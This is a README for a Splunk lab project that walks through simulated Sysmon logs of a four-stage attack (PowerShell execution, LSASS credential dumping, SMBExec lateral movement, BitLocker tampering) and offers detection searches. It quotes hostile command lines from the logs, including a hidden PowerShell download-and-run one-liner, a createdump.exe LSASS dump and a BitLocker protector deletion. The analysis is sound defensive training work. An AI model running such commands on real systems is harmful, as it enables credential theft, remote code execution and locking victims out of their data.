# Splunk-Kill-Chain-Analysis
Splunk analysis of a simulated four-stage kill chain using Sysmon logs, mapped to MITRE ATT&amp;CK
# Kill Chain Analysis with Splunk

## 1. Overview

In this project I analysed Windows Sysmon logs in Splunk to study four stages of an attack: execution, credential access, lateral movement and impact.

> **About the data:** the logs are public attack simulations from [Splunk attack_data](https://github.com/splunk/attack_data). The four files come from separate lab runs on different dates, so this is a **simulated kill chain**, not one real incident.

## 2. Lab setup

| Item | Details |
|---|---|
| Platform | Ubuntu in VirtualBox |
| SIEM | Splunk Enterprise |
| Log type | Windows Sysmon (XML) |
| Index | `killchain2` |
| Source type | `sysmon_data` (one event per line) |
| Total events | 10 |

| Stage | MITRE ATT&CK | File | Events |
|---|---|---|---|
| Execution | T1059.001 PowerShell | `captcha_windows-sysmon.txt` | 1 |
| Credential access | T1003.001 LSASS Memory | `createdump_windows-sysmon.txt` | 5 |
| Lateral movement | T1021.002 SMB/Windows Admin Shares | `smbexec_windows-sysmon.txt` | 3 |
| Impact | T1486 Data Encrypted for Impact | `bitlocker_sus_commands.txt` | 1 |

## 3. Data ingestion

I uploaded each file through **Settings → Add Data → Upload**.

![Upload review: captcha log](screenshots/S1.png)
![Upload review: createdump log](screenshots/S2.png)
![Upload review: smbexec log](screenshots/S3.png)
![Upload review: BitLocker log](screenshots/S4.png)
![Successful upload](screenshots/S5.png)

**Problem I fixed:** on my first attempt, each file was indexed as a single large event. I changed the event breaking to **Every Line** and uploaded the files again into a new index, which gave 10 separate events.

## 4. Checking the data

```spl
index="killchain2"
```

![All ten events](screenshots/S6.png)

The `Time` column here does not show when the activity happened. The real timestamp is inside each event, in the `UtcTime` field.

## 5. Extracting the fields

```spl
index=killchain2
| rex "Name='UtcTime'>(?<EventTime>[^<]+)"
| rex "Name='Image'>(?<Image>[^<]+)"
| rex "Name='CommandLine'>(?<CommandLine>[^<]+)"
| sort 0 EventTime
| table EventTime Image CommandLine
```

![Events sorted by real event time](screenshots/S7.png)

This table is sorted by real time. Below, I go through the events in **kill chain order** instead.

## 6. Event analysis

### Stage 1: Execution (T1059.001)

**Time:** 2025-05-14 19:01:22 UTC | **Host:** ar-win-2 | **Parent:** `explorer.exe`

```
PowerShell.exe -NoP -WindowStyle Hidden -Command "iex (irm 'hxxps://aatox[.]com/verify/45.ps1')"
# "I am not a robot | Captcha Verification Hash: 7680"
```

**What I saw:** PowerShell started with a hidden window, set to download a script and run it directly. The command ends with fake captcha text.

**Why it is suspicious:** the parent is `explorer.exe`, which fits a user being tricked into pasting and running the command.

**What I would do:** isolate the host, block the domain and check for further PowerShell activity.
**Detection idea:** Search for hidden PowerShell that downloads and runs code. IEX (Invoke-Expression) runs downloaded text as code, so IEX plus WindowStyle Hidden is a red flag.
index=killchain2 "WindowStyle Hidden" "iex"

### Stage 2: Credential access (T1003.001)

**Time:** 2023-01-21 12:43:15 to 13:02:33 UTC | **Host:** win-host-mhaag-attack-range-622

```
createdump.exe -u -f C:\Users\ADMINI~1\AppData\Local\Temp\2\dotnet-lsass.dmp
```

**What I saw:** five runs of `createdump.exe`. Two were started by `powershell.exe` and three by `pwsh.exe`. The first command also includes the number `632`, which may be a process ID.

**Why it is suspicious:** the output file name points to LSASS, the process that holds login secrets. `createdump.exe` is a legitimate Microsoft tool that is being misused here. These events show the attempts, not whether the dump succeeded.

**What I would do:** look for the dump file, remove it safely and reset the affected passwords.
**Detection idea:** Search for createdump.exe writing a dump of LSASS, the Windows process that holds login secrets.
index=killchain2 "createdump.exe" "lsass"

### Stage 3: Lateral movement (T1021.002)

**Time:** 2023-04-21 16:20:56 UTC | **Host:** ar-win-2.attackrange.local

| Order | Process | Activity |
|---|---|---|
| 1 | `services.exe` | Registry value set for a service named `BTOBTO` |
| 2 | `cmd.exe` (parent `services.exe`) | Writes commands into `rIIBPrqF.bat`, runs it, then deletes it |
| 3 | `cmd.exe` (parent `cmd.exe`) | Runs `rIIBPrqF.bat` as SYSTEM |

**Why it is suspicious:** random service and file names, output redirected to the `C$` share, and self-deletion are typical of SMBExec.

**What I would do:** find the source of the connection, review admin account use and check other hosts for similar services.
**Detection idea:** Search for a service whose ImagePath launches cmd.exe through COMSPEC, which is typical of SMBExec.
index=killchain2 "ImagePath" "COMSPEC"

### Stage 4: Impact (T1486)

**Time:** 2025-01-22 20:14:02 UTC | **Host:** VICTIM_PC.ATTACK_RANGE.LAN | **Parent:** `cmd.exe`

```
Manage-bde -protectors -delete C:
```

**What I saw:** an administrator-level command deleting the BitLocker key protectors on drive C:.

**Why it is suspicious:** attackers can abuse BitLocker to lock victims out. This single event does **not** prove that data was encrypted.

**What I would do:** check the drive's BitLocker status, restore protectors and confirm backups.
**Detection idea:** Search for manage-bde deleting key protectors.
index=killchain2 "manage-bde" "protectors" "delete"

## 7. Detection ideas

```spl
index=killchain2 "WindowStyle Hidden" "iex"
index=killchain2 "createdump.exe" "lsass"
index=killchain2 "ImagePath" "COMSPEC"
index=killchain2 "manage-bde" "protectors" "delete"
```

Run each line as a separate search. These are starting points and would need tuning on real data.


All data is simulated attack data created for training and research. I did not collect it from a real network, and all credit for the datasets goes to the Splunk Threat Research Team.

## 8. What I learned

- Event breaking has to be right before any analysis.
- Index time and event time are different things.
- `rex` can pull useful fields out of raw XML.
- Process, parent process and command line together tell most of the story.
- A report should say what the evidence does not prove.

## Data Source

The logs used in this project come from the public Splunk attack_data repository:
https://github.com/splunk/attack_data

Datasets used (all under datasets/attack_techniques):
- T1059.001 (atomic_red_team): captcha Sysmon log
- T1003.001 (atomic_red_team): createdump Sysmon log
- T1021.002 (atomic_red_team): smbexec Sysmon log
- T1486 (bitlocker_suspicious_commands): BitLocker Sysmon log
